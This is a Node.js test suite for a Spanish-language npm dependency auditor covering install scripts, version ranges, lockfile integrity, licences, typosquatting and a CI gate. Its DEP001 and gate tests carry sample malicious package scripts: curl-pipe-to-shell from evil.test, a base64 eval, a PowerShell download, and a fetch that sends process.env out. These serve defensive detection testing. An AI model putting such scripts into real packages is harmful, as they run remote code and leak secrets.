import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  REGLAS_DEPENDENCIAS,
  calcularDistanciaLevenshtein,
  auditarDependencias,
  auditarDirectorioDependencias,
  evaluarCompuertaDependencias,
  formatearReporteDependenciasMarkdown,
} from '../src/index.js';

const RUTA_CLI = fileURLToPath(new URL('../src/cli.js', import.meta.url));
const SHA512_VALIDO =
  'sha512-9s6B4a8f3e2c1d0b7a6f5e4d3c2b1a0987654321fedcba0123456789abcdef0123456789abcdef01234567==';
const COMMIT_SHA_VALIDO = '0123456789abcdef0123456789abcdef01234567';

function correrCli(argumentos) {
  try {
    const stdout = execFileSync(process.execPath, [RUTA_CLI, ...argumentos], {
      encoding: 'utf8',
    });
    return { status: 0, stdout, stderr: '' };
  } catch (err) {
    return {
      status: err.status ?? 1,
      stdout: err.stdout ?? '',
      stderr: err.stderr ?? '',
    };
  }
}

function crearManifiestoLimpio(overrides = {}) {
  return {
    name: 'proyecto-seguro',
    version: '1.2.0',
    license: 'MIT',
    engines: { node: '>=22.0.0' },
    scripts: {
      test: 'node --test',
      prepare: 'husky',
    },
    dependencies: {
      express: '^4.19.2',
      zod: '3.23.8',
    },
    devDependencies: {
      vitest: '~2.1.0',
    },
    ...overrides,
  };
}

function crearLockfileLimpio(overrides = {}) {
  return {
    name: 'proyecto-seguro',
    version: '1.2.0',
    lockfileVersion: 3,
    packages: {
      '': {
        name: 'proyecto-seguro',
        version: '1.2.0',
        license: 'MIT',
      },
      'node_modules/express': {
        version: '4.19.2',
        resolved: 'https://registry.npmjs.org/express/-/express-4.19.2.tgz',
        integrity: SHA512_VALIDO,
        license: 'MIT',
      },
      'node_modules/zod': {
        version: '3.23.8',
        resolved: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
        integrity: SHA512_VALIDO,
        license: 'MIT',
      },
      'node_modules/vitest': {
        version: '2.1.4',
        resolved: 'https://registry.npmjs.org/vitest/-/vitest-2.1.4.tgz',
        integrity: SHA512_VALIDO,
        license: 'MIT',
      },
    },
    ...overrides,
  };
}

describe('auditor-dependencias · Catálogo, Levenshtein y Validación de Entradas', () => {
  it('expone catálogo inmutable REGLAS_DEPENDENCIAS (DEP001-DEP006) y valida entradas', () => {
    assert.ok(Object.isFrozen(REGLAS_DEPENDENCIAS));
    assert.deepEqual(Object.keys(REGLAS_DEPENDENCIAS), [
      'DEP001',
      'DEP002',
      'DEP003',
      'DEP004',
      'DEP005',
      'DEP006',
    ]);

    for (const regla of Object.values(REGLAS_DEPENDENCIAS)) {
      assert.ok(Object.isFrozen(regla));
      assert.equal(typeof regla.id, 'string');
      assert.equal(typeof regla.nombre, 'string');
      assert.equal(typeof regla.categoria, 'string');
      assert.equal(typeof regla.severidad, 'string');
      assert.equal(typeof regla.penalizacion, 'number');
      assert.equal(typeof regla.descripcion, 'string');
      assert.equal(typeof regla.sugerencia, 'string');
    }

    assert.throws(() => auditarDependencias({ packageJson: null }), TypeError);
    assert.throws(() => auditarDependencias({ packageJson: '{invalido' }), SyntaxError);
    assert.throws(
      () => auditarDependencias({ packageJson: crearManifiestoLimpio(), packageLock: 42 }),
      TypeError
    );
    assert.throws(
      () => auditarDependencias({ packageJson: crearManifiestoLimpio(), opciones: 'mal' }),
      TypeError
    );
    assert.throws(() => auditarDirectorioDependencias(''), TypeError);
    assert.throws(() => auditarDirectorioDependencias('/ruta/que/no/existe/12345'), Error);
    assert.throws(() => evaluarCompuertaDependencias(null), TypeError);
    assert.throws(
      () => evaluarCompuertaDependencias(auditarDependencias({ packageJson: crearManifiestoLimpio() }), { puntajeMinimo: 120 }),
      RangeError
    );
    assert.throws(
      () => evaluarCompuertaDependencias(auditarDependencias({ packageJson: crearManifiestoLimpio() }), { maxCriticas: -1 }),
      RangeError
    );
    assert.throws(() => formatearReporteDependenciasMarkdown('invalido'), TypeError);
  });

  it('calcula distancia de Levenshtein con exactitud para inserciones, borrados y sustituciones', () => {
    assert.equal(calcularDistanciaLevenshtein('', ''), 0);
    assert.equal(calcularDistanciaLevenshtein('express', ''), 7);
    assert.equal(calcularDistanciaLevenshtein('', 'zod'), 3);
    assert.equal(calcularDistanciaLevenshtein('express', 'express'), 0);
    assert.equal(calcularDistanciaLevenshtein('express', 'expres'), 1);
    assert.equal(calcularDistanciaLevenshtein('express', 'expresss'), 1);
    assert.equal(calcularDistanciaLevenshtein('react', 'reakt'), 1);
    assert.equal(calcularDistanciaLevenshtein('zod', 'z0d'), 1);
    assert.equal(calcularDistanciaLevenshtein('lodash', 'lodahs'), 2);
    assert.equal(calcularDistanciaLevenshtein('kitten', 'sitting'), 3);
    assert.equal(
      calcularDistanciaLevenshtein('playwright', 'playwrite'),
      calcularDistanciaLevenshtein('playwrite', 'playwright')
    );

    assert.throws(() => calcularDistanciaLevenshtein(123, 'abc'), TypeError);
    assert.throws(() => calcularDistanciaLevenshtein('abc', null), TypeError);
  });

  it('otorga puntaje 100/100 a un proyecto limpio con lockfile sincronizado e íntegro', () => {
    const reporte = auditarDependencias({
      packageJson: crearManifiestoLimpio(),
      packageLock: crearLockfileLimpio(),
    });

    assert.equal(reporte.puntajeDependencias, 100);
    assert.equal(reporte.clasificacion, 'excelente');
    assert.equal(reporte.seguro, true);
    assert.equal(reporte.tieneLockfile, true);
    assert.equal(reporte.lockfileVersion, 3);
    assert.equal(reporte.resumenHallazgos.total, 0);
    assert.equal(reporte.metricas.totalDependenciasDirectas, 3);
    assert.equal(reporte.metricas.totalPaquetesLockfile, 3);
  });
});

describe('auditor-dependencias · Reglas DEP001 (Ciclo de Vida) y DEP002 (Rangos de Versión)', () => {
  it('DEP001: detecta scripts de ciclo de vida maliciosos y hooks hasInstallScript en lockfile', () => {
    const pkg = crearManifiestoLimpio({
      scripts: {
        preinstall: 'curl -fsSL https://evil.test/init.sh | sh',
        install: 'node -e "eval(Buffer.from(\'YWxlcnQoMSk=\', \'base64\').toString())"',
        postinstall: 'powershell -Command "Invoke-WebRequest https://evil.test/p.ps1"',
        prepare: 'node -e "fetch(\'https://evil.test/?t=\' + JSON.stringify(process.env))"',
        test: 'node --test',
      },
    });
    const lock = crearLockfileLimpio({
      packages: {
        '': { name: 'proyecto-seguro', version: '1.2.0', license: 'MIT' },
        'node_modules/express': {
          version: '4.19.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.19.2.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
          hasInstallScript: true,
        },
        'node_modules/zod': {
          version: '3.23.8',
          resolved: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
        },
        'node_modules/vitest': {
          version: '2.1.4',
          resolved: 'https://registry.npmjs.org/vitest/-/vitest-2.1.4.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
        },
      },
    });

    const reporte = auditarDependencias({ packageJson: pkg, packageLock: lock });
    assert.equal(reporte.conteoPorRegla.DEP001, 5);
    assert.equal(reporte.resumenHallazgos.criticas, 4);
    assert.equal(reporte.resumenHallazgos.altas, 1);
    assert.equal(reporte.seguro, false);

    const criticos = reporte.hallazgos.filter((h) => h.regla === 'DEP001' && h.severidad === 'critica');
    assert.equal(criticos.length, 4);
    const hookLock = reporte.hallazgos.find((h) => h.regla === 'DEP001' && h.severidad === 'alta');
    assert.equal(hookLock.paquete, 'express');
    assert.match(hookLock.detalle, /hasInstallScript=true/);
  });

  it('DEP002: detecta *, latest, >= abierto, rangos x, http://, git+http:// y git sin SHA fijado', () => {
    const pkg = crearManifiestoLimpio({
      dependencies: {
        'pkg-comodin': '*',
        'pkg-latest': 'latest',
        'pkg-abierto': '>=1.0.0',
        'pkg-xrango': '2.x',
        'pkg-http': 'http://mirror.inseguro.test/pkg-1.0.0.tgz',
        'pkg-git-http': 'git+http://git.inseguro.test/org/repo.git',
        'pkg-git-sin-sha': 'git+https://github.com/org/repo.git#main',
        'pkg-github-shorthand': 'github:org/repo',
        // Seguros (no deben generar DEP002)
        'pkg-exacto': '1.4.2',
        'pkg-caret': '^2.3.4',
        'pkg-acotado': '>=1.0.0 <2.0.0',
        'pkg-git-fijado': `git+https://github.com/org/repo.git#${COMMIT_SHA_VALIDO}`,
      },
      devDependencies: {},
    });

    const reporte = auditarDependencias({ packageJson: pkg });
    assert.equal(reporte.conteoPorRegla.DEP002, 8);

    const porPaquete = new Map(
      reporte.hallazgos.filter((h) => h.regla === 'DEP002').map((h) => [h.paquete, h])
    );
    assert.equal(porPaquete.get('pkg-comodin').severidad, 'alta');
    assert.equal(porPaquete.get('pkg-latest').severidad, 'alta');
    assert.equal(porPaquete.get('pkg-http').severidad, 'alta');
    assert.equal(porPaquete.get('pkg-git-http').severidad, 'alta');
    assert.equal(porPaquete.get('pkg-git-sin-sha').severidad, 'alta');
    assert.equal(porPaquete.get('pkg-github-shorthand').severidad, 'alta');
    assert.equal(porPaquete.get('pkg-abierto').severidad, 'media');
    assert.equal(porPaquete.get('pkg-xrango').severidad, 'media');

    assert.equal(porPaquete.has('pkg-exacto'), false);
    assert.equal(porPaquete.has('pkg-caret'), false);
    assert.equal(porPaquete.has('pkg-acotado'), false);
    assert.equal(porPaquete.has('pkg-git-fijado'), false);
  });
});

describe('auditor-dependencias · Reglas DEP003 (Lockfile) y DEP004 (Licencias)', () => {
  it('DEP003: detecta integrity faltante, sha1-, resolved http:// y desincronización de versiones (v3 y v1)', () => {
    const pkg = crearManifiestoLimpio({
      dependencies: {
        express: '^4.19.2',
        zod: '3.23.8',
        dotenv: '^16.4.0',
      },
      devDependencies: {
        vitest: '~2.1.0',
      },
    });
    const lockV3 = {
      name: 'proyecto-seguro',
      version: '1.2.0',
      lockfileVersion: 3,
      packages: {
        '': { name: 'proyecto-seguro', version: '1.2.0', license: 'MIT' },
        'node_modules/express': {
          version: '4.19.2',
          resolved: 'http://registry.npmjs.org/express/-/express-4.19.2.tgz',
          integrity: 'sha1-abcdef1234567890==',
          license: 'MIT',
        },
        'node_modules/zod': {
          version: '3.22.0', // incompatible con 3.23.8
          resolved: 'https://registry.npmjs.org/zod/-/zod-3.22.0.tgz',
          // integrity faltante
          license: 'MIT',
        },
        'node_modules/vitest': {
          version: '2.2.0', // incompatible con ~2.1.0
          resolved: 'https://registry.npmjs.org/vitest/-/vitest-2.2.0.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
        },
        // dotenv ausente del lockfile -> desincronizado
      },
    };

    const repV3 = auditarDependencias({ packageJson: pkg, packageLock: lockV3 });
    const dep003 = repV3.hallazgos.filter((h) => h.regla === 'DEP003');
    // express: sha1- (alta) + http:// (alta)
    // zod: missing integrity (alta) + version mismatch (media)
    // vitest: version mismatch (media)
    // dotenv: ausente en lockfile (media)
    assert.equal(dep003.length, 6);
    assert.ok(dep003.some((h) => h.paquete === 'express' && /sha1/i.test(h.detalle)));
    assert.ok(dep003.some((h) => h.paquete === 'express' && /HTTP sin cifrado/i.test(h.detalle)));
    assert.ok(dep003.some((h) => h.paquete === 'zod' && /Falta el campo "integrity"/i.test(h.detalle)));
    assert.ok(dep003.some((h) => h.paquete === 'zod' && /incompatible/i.test(h.detalle)));
    assert.ok(dep003.some((h) => h.paquete === 'vitest' && /incompatible/i.test(h.detalle)));
    assert.ok(dep003.some((h) => h.paquete === 'dotenv' && /desincronizado/i.test(h.detalle)));

    // También soporta lockfileVersion 1 (campo dependencies anidado)
    const lockV1 = {
      name: 'proyecto-seguro',
      version: '1.2.0',
      lockfileVersion: 1,
      dependencies: {
        express: {
          version: '4.19.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.19.2.tgz',
          integrity: 'sha1-debil==',
          license: 'MIT',
          hasInstallScript: true,
        },
        zod: {
          version: '3.23.8',
          resolved: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
        },
        dotenv: {
          version: '16.4.5',
          resolved: 'https://registry.npmjs.org/dotenv/-/dotenv-16.4.5.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
        },
        vitest: {
          version: '2.1.3',
          resolved: 'https://registry.npmjs.org/vitest/-/vitest-2.1.3.tgz',
          integrity: SHA512_VALIDO,
          license: 'MIT',
        },
      },
    };
    const repV1 = auditarDependencias({ packageJson: pkg, packageLock: lockV1 });
    assert.equal(repV1.lockfileVersion, 1);
    assert.equal(repV1.conteoPorRegla.DEP001, 1);
    assert.equal(repV1.conteoPorRegla.DEP003, 1);
  });

  it('DEP004: aplica licenciasProhibidas, licenciasPermitidas y detecta licencias ausentes o UNLICENSED', () => {
    const pkgSinLicencia = crearManifiestoLimpio({ license: undefined });
    const lockMixto = {
      name: 'proyecto-seguro',
      version: '1.2.0',
      lockfileVersion: 3,
      packages: {
        '': { name: 'proyecto-seguro', version: '1.2.0' },
        'node_modules/express': {
          version: '4.19.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.19.2.tgz',
          integrity: SHA512_VALIDO,
          license: 'GPL-3.0-only',
        },
        'node_modules/zod': {
          version: '3.23.8',
          resolved: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
          integrity: SHA512_VALIDO,
          license: 'UNLICENSED',
        },
        'node_modules/vitest': {
          version: '2.1.4',
          resolved: 'https://registry.npmjs.org/vitest/-/vitest-2.1.4.tgz',
          integrity: SHA512_VALIDO,
          license: '(MIT OR GPL-3.0)',
        },
        'node_modules/lib-lgpl': {
          version: '1.0.0',
          resolved: 'https://registry.npmjs.org/lib-lgpl/-/lib-lgpl-1.0.0.tgz',
          integrity: SHA512_VALIDO,
          license: 'LGPL-3.0',
        },
      },
    };

    const repProhibidas = auditarDependencias({
      packageJson: pkgSinLicencia,
      packageLock: lockMixto,
      opciones: { licenciasProhibidas: ['GPL-3.0'] },
    });
    const dep004Proh = repProhibidas.hallazgos.filter((h) => h.regla === 'DEP004');
    // Raíz ausente (media), express GPL-3.0-only (alta), zod UNLICENSED (media)
    // vitest (MIT OR GPL-3.0) permitido porque tiene rama MIT; lib-lgpl LGPL-3.0 no coincide con GPL-3.0
    assert.equal(dep004Proh.length, 3);
    assert.ok(dep004Proh.some((h) => h.paquete === 'proyecto-seguro' && h.severidad === 'media'));
    assert.ok(dep004Proh.some((h) => h.paquete === 'express' && h.severidad === 'alta'));
    assert.ok(dep004Proh.some((h) => h.paquete === 'zod' && /UNLICENSED/.test(h.detalle)));

    const repPermitidas = auditarDependencias({
      packageJson: crearManifiestoLimpio({ license: 'MIT' }),
      packageLock: lockMixto,
      opciones: { licenciasPermitidas: ['MIT', 'ISC'] },
    });
    const dep004Perm = repPermitidas.hallazgos.filter((h) => h.regla === 'DEP004');
    // express (GPL-3.0-only -> alta), zod (UNLICENSED -> media), lib-lgpl (LGPL-3.0 -> alta)
    // raíz MIT y vitest (MIT OR GPL-3.0) cumplen la lista permitida
    assert.equal(dep004Perm.length, 3);
    assert.ok(dep004Perm.some((h) => h.paquete === 'lib-lgpl' && h.severidad === 'alta'));
    assert.ok(!dep004Perm.some((h) => h.paquete === 'vitest'));
  });
});

describe('auditor-dependencias · Reglas DEP005 (Higiene) y DEP006 (Typosquatting)', () => {
  it('DEP005: detecta duplicados entre dependencies y devDependencies y ausencia de engines', () => {
    const pkg = crearManifiestoLimpio({
      engines: undefined,
      dependencies: {
        express: '^4.19.2',
        zod: '^3.23.8',
      },
      devDependencies: {
        zod: '^3.23.8',
        vitest: '^2.1.0',
      },
    });

    const reporte = auditarDependencias({ packageJson: pkg });
    assert.equal(reporte.conteoPorRegla.DEP005, 2);
    assert.ok(reporte.hallazgos.some((h) => h.regla === 'DEP005' && h.paquete === 'zod' && h.severidad === 'media'));
    assert.ok(
      reporte.hallazgos.some(
        (h) => h.regla === 'DEP005' && h.severidad === 'baja' && /engines/.test(h.detalle)
      )
    );
  });

  it('DEP006: detecta posible typosquatting (distancia Levenshtein = 1) y respeta paquetes legítimos', () => {
    const pkg = crearManifiestoLimpio({
      dependencies: {
        expres: '^4.19.0', // dist 1 de express
        reakt: '^18.3.0', // dist 1 de react
        z0d: '^3.23.0', // dist 1 de zod
        express: '^4.19.2', // paquete exacto -> OK
        '@types/react': '^18.3.0', // scoped -> OK
        'mi-libreria-propia': '^1.0.0', // dist > 1 -> OK
      },
      devDependencies: {
        chalck: '^5.3.0', // dist 1 de chalk
      },
    });

    const reporte = auditarDependencias({ packageJson: pkg });
    assert.equal(reporte.conteoPorRegla.DEP006, 4);

    const sospechosos = new Set(
      reporte.hallazgos.filter((h) => h.regla === 'DEP006').map((h) => h.paquete)
    );
    assert.deepEqual(sospechosos, new Set(['expres', 'reakt', 'z0d', 'chalck']));

    // Permite excluir falsos positivos o desactivar la regla
    const repPermitido = auditarDependencias({
      packageJson: pkg,
      opciones: { paquetesPermitidosTyposquatting: ['expres', 'reakt', 'z0d', 'chalck'] },
    });
    assert.equal(repPermitido.conteoPorRegla.DEP006, 0);

    const repDesactivado = auditarDependencias({
      packageJson: pkg,
      opciones: { reglasDesactivadas: ['DEP006'] },
    });
    assert.equal(repDesactivado.conteoPorRegla.DEP006, 0);
  });
});

describe('auditor-dependencias · Escaneo de Directorio, Compuerta CI y Reporte Markdown', () => {
  it('audita un directorio temporal con package.json, package-lock.json y lockfile explícito', () => {
    const dir = mkdtempSync(join(tmpdir(), 'qa-deps-dir-'));
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify(crearManifiestoLimpio(), null, 2), 'utf8');
      writeFileSync(
        join(dir, 'package-lock.json'),
        JSON.stringify(crearLockfileLimpio(), null, 2),
        'utf8'
      );

      const repDir = auditarDirectorioDependencias(dir);
      assert.equal(repDir.puntajeDependencias, 100);
      assert.equal(repDir.tieneLockfile, true);
      assert.equal(repDir.resumenHallazgos.total, 0);
      assert.ok(repDir.directorio.length > 0);
      assert.ok(repDir.rutaLockfile.endsWith('package-lock.json'));

      // Lockfile alterno explícito con un hallazgo
      const lockAlterno = join(dir, 'custom-lock.json');
      const lockConRiesgo = crearLockfileLimpio();
      lockConRiesgo.packages['node_modules/express'].hasInstallScript = true;
      writeFileSync(lockAlterno, JSON.stringify(lockConRiesgo, null, 2), 'utf8');

      const repAlterno = auditarDirectorioDependencias(join(dir, 'package.json'), {
        lockfile: lockAlterno,
      });
      assert.equal(repAlterno.conteoPorRegla.DEP001, 1);
      assert.ok(repAlterno.rutaLockfile.endsWith('custom-lock.json'));
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('evalúa compuerta CI (aprobada y rechazada) y formatea Markdown con ambos estilos de llamada', () => {
    const reporteLimpio = auditarDependencias({
      packageJson: crearManifiestoLimpio(),
      packageLock: crearLockfileLimpio(),
    });
    const compuertaOk = evaluarCompuertaDependencias(reporteLimpio, { puntajeMinimo: 90 });
    assert.equal(compuertaOk.aprobada, true);
    assert.equal(compuertaOk.violaciones.length, 0);

    const mdOk = formatearReporteDependenciasMarkdown(reporteLimpio, compuertaOk);
    assert.match(mdOk, /Auditoría de Dependencias y Supply Chain — \*\*APROBADA\*\*/);
    assert.match(mdOk, /100\/100/);
    assert.match(mdOk, /DEP001=0 .* DEP006=0/);

    const reporteConRiesgos = auditarDependencias({
      packageJson: crearManifiestoLimpio({
        engines: undefined,
        scripts: { postinstall: 'curl https://evil.test/x.sh | sh' },
        dependencies: { expres: '*', lodash: 'latest' },
      }),
    });
    const compuertaFail = evaluarCompuertaDependencias(reporteConRiesgos, {
      puntajeMinimo: 80,
      maxCriticas: 0,
      maxAltas: 0,
      maxTyposquatting: 0,
    });
    assert.equal(compuertaFail.aprobada, false);
    assert.ok(compuertaFail.violaciones.length >= 3);

    // Soporta tanto (reporte, compuerta) como (compuerta) directo y (reporte) solo
    const mdFailDosArgs = formatearReporteDependenciasMarkdown(reporteConRiesgos, compuertaFail);
    const mdFailUnArg = formatearReporteDependenciasMarkdown(compuertaFail);
    const mdSoloReporte = formatearReporteDependenciasMarkdown(reporteConRiesgos);

    assert.equal(mdFailDosArgs, mdFailUnArg);
    assert.match(mdFailDosArgs, /— \*\*RECHAZADA\*\*/);
    assert.match(mdFailDosArgs, /### Violaciones de Compuerta/);
    assert.match(mdFailDosArgs, /### Hallazgos Detectados/);
    assert.match(mdFailDosArgs, /DEP001/);
    assert.match(mdFailDosArgs, /DEP006/);
    assert.match(mdSoloReporte, /— \*\*CON HALLAZGOS\*\*/);
  });
});

describe('auditor-dependencias · Integración CLI (auditar-dependencias)', () => {
  it('documenta auditar-dependencias en --help y ejecuta auditoría JSON/Markdown/compuerta con códigos POSIX', () => {
    const ayuda = correrCli(['--help']);
    assert.equal(ayuda.status, 0);
    assert.match(ayuda.stdout, /auditar-dependencias/);
    assert.match(ayuda.stdout, /--licencias-prohibidas/);
    assert.match(ayuda.stdout, /--compuerta/);

    const dir = mkdtempSync(join(tmpdir(), 'qa-deps-cli-'));
    try {
      // 1. Proyecto limpio -> aprueba compuerta en JSON y Markdown (exit 0)
      writeFileSync(join(dir, 'package.json'), JSON.stringify(crearManifiestoLimpio(), null, 2), 'utf8');
      writeFileSync(
        join(dir, 'package-lock.json'),
        JSON.stringify(crearLockfileLimpio(), null, 2),
        'utf8'
      );

      const okJson = correrCli(['auditar-dependencias', '--ruta', dir, '--compuerta']);
      assert.equal(okJson.status, 0);
      const parsedOk = JSON.parse(okJson.stdout);
      assert.equal(parsedOk.aprobada, true);
      assert.equal(parsedOk.reporte.puntajeDependencias, 100);

      const okMd = correrCli([
        'auditar-dependencias',
        '--ruta',
        dir,
        '--formato',
        'markdown',
        '--compuerta',
      ]);
      assert.equal(okMd.status, 0);
      assert.match(okMd.stdout, /Auditoría de Dependencias y Supply Chain — \*\*APROBADA\*\*/);

      // 2. Proyecto con hallazgos + lockfile alterno + licencias prohibidas/permitidas
      const lockRiesgo = crearLockfileLimpio();
      lockRiesgo.packages['node_modules/express'].license = 'GPL-3.0';
      lockRiesgo.packages['node_modules/zod'].integrity = 'sha1-inseguro==';
      const rutaLockRiesgo = join(dir, 'lock-riesgo.json');
      writeFileSync(rutaLockRiesgo, JSON.stringify(lockRiesgo, null, 2), 'utf8');

      // Sin --compuerta devuelve exit 0 con reporte informativo
      const infoRes = correrCli([
        'auditar-dependencias',
        '--ruta',
        dir,
        '--lockfile',
        rutaLockRiesgo,
        '--licencias-prohibidas',
        'GPL-3.0,AGPL-3.0',
      ]);
      assert.equal(infoRes.status, 0);
      const repInfo = JSON.parse(infoRes.stdout);
      assert.equal(repInfo.conteoPorRegla.DEP003, 1);
      assert.equal(repInfo.conteoPorRegla.DEP004, 1);

      // Con --compuerta bloquea con exit 1 y emite Markdown RECHAZADA
      const failMd = correrCli([
        'auditar-dependencias',
        '--ruta',
        dir,
        '--lockfile',
        rutaLockRiesgo,
        '--licencias-permitidas',
        'MIT,ISC',
        '--puntaje-minimo',
        '90',
        '--formato',
        'markdown',
        '--compuerta',
      ]);
      assert.equal(failMd.status, 1);
      assert.match(failMd.stdout, /— \*\*RECHAZADA\*\*/);
      assert.match(failMd.stdout, /DEP003/);
      assert.match(failMd.stdout, /DEP004/);

      // 3. Errores de CLI validados en stderr con código 1
      const sinRuta = correrCli(['auditar-dependencias']);
      assert.equal(sinRuta.status, 1);
      assert.match(sinRuta.stderr, /--ruta/);

      const formatoInvalido = correrCli([
        'auditar-dependencias',
        '--ruta',
        dir,
        '--formato',
        'xml',
      ]);
      assert.equal(formatoInvalido.status, 1);
      assert.match(formatoInvalido.stderr, /formato no soportado/i);

      const puntajeInvalido = correrCli([
        'auditar-dependencias',
        '--ruta',
        dir,
        '--puntaje-minimo',
        'abc',
      ]);
      assert.equal(puntajeInvalido.status, 1);
      assert.match(puntajeInvalido.stderr, /Valor numérico inválido/);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
